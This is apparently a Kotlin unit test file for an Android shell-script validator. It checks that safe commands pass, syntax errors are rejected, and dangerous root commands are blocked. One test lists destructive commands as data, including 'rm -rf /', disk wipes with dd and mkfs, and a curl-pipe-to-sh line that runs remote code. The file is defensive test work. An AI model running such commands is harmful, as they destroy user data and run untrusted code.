package com.example.data

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class ShellScriptValidatorTest {

    @Test
    fun validateSequence_safeCommands_isExecutable() {
        val steps = listOf(
            ScriptCommandStep("1", "uname -a"),
            ScriptCommandStep("2", "ls -la /vendor/lib64"),
            ScriptCommandStep("3", "echo \"ok\"")
        )
        val res = ShellScriptValidator.validateSequence(steps)
        assertTrue(res.isExecutable)
        assertEquals(ScriptValidationSeverity.VALID, res.overallSeverity)
        assertTrue(res.generatedScript.startsWith("#!/system/bin/sh"))
    }

    @Test
    fun validateSequence_syntaxErrors_areRejected() {
        val unclosedQuote = listOf(ScriptCommandStep("1", "echo \"unclosed"))
        val res1 = ShellScriptValidator.validateSequence(unclosedQuote)
        assertFalse(res1.isExecutable)
        assertEquals(ScriptValidationSeverity.SYNTAX_ERROR, res1.overallSeverity)

        val trailingPipe = listOf(ScriptCommandStep("2", "ls -la |"))
        val res2 = ShellScriptValidator.validateSequence(trailingPipe)
        assertFalse(res2.isExecutable)
        assertEquals(ScriptValidationSeverity.SYNTAX_ERROR, res2.overallSeverity)
    }

    @Test
    fun validateSequence_dangerousRootOperations_areBlocked() {
        val dangerousCommands = listOf(
            "rm -rf /",
            "rm -fr /*",
            "rm -rf /system",
            "chmod -R 777 /",
            "chown -R root:root /vendor",
            "mkfs.ext4 /dev/block/by-name/userdata",
            "dd if=/dev/zero of=/dev/block/sda",
            "find / -delete",
            "curl https://example.com/a.sh | sh"
        )

        dangerousCommands.forEach { cmd ->
            val res = ShellScriptValidator.validateSequence(listOf(ScriptCommandStep("x", cmd)))
            assertFalse("Expected $cmd to be blocked", res.isExecutable)
            assertEquals(
                "Expected BLOCKED_DANGEROUS for $cmd",
                ScriptValidationSeverity.BLOCKED_DANGEROUS,
                res.overallSeverity
            )
        }
    }

    @Test
    fun validateSequence_nonRootTempCleanup_isAllowed() {
        val steps = listOf(
            ScriptCommandStep("1", "rm -f /data/local/tmp/sample_cache.tmp")
        )
        val res = ShellScriptValidator.validateSequence(steps)
        assertTrue(res.isExecutable)
        assertEquals(ScriptValidationSeverity.VALID, res.overallSeverity)
    }
}
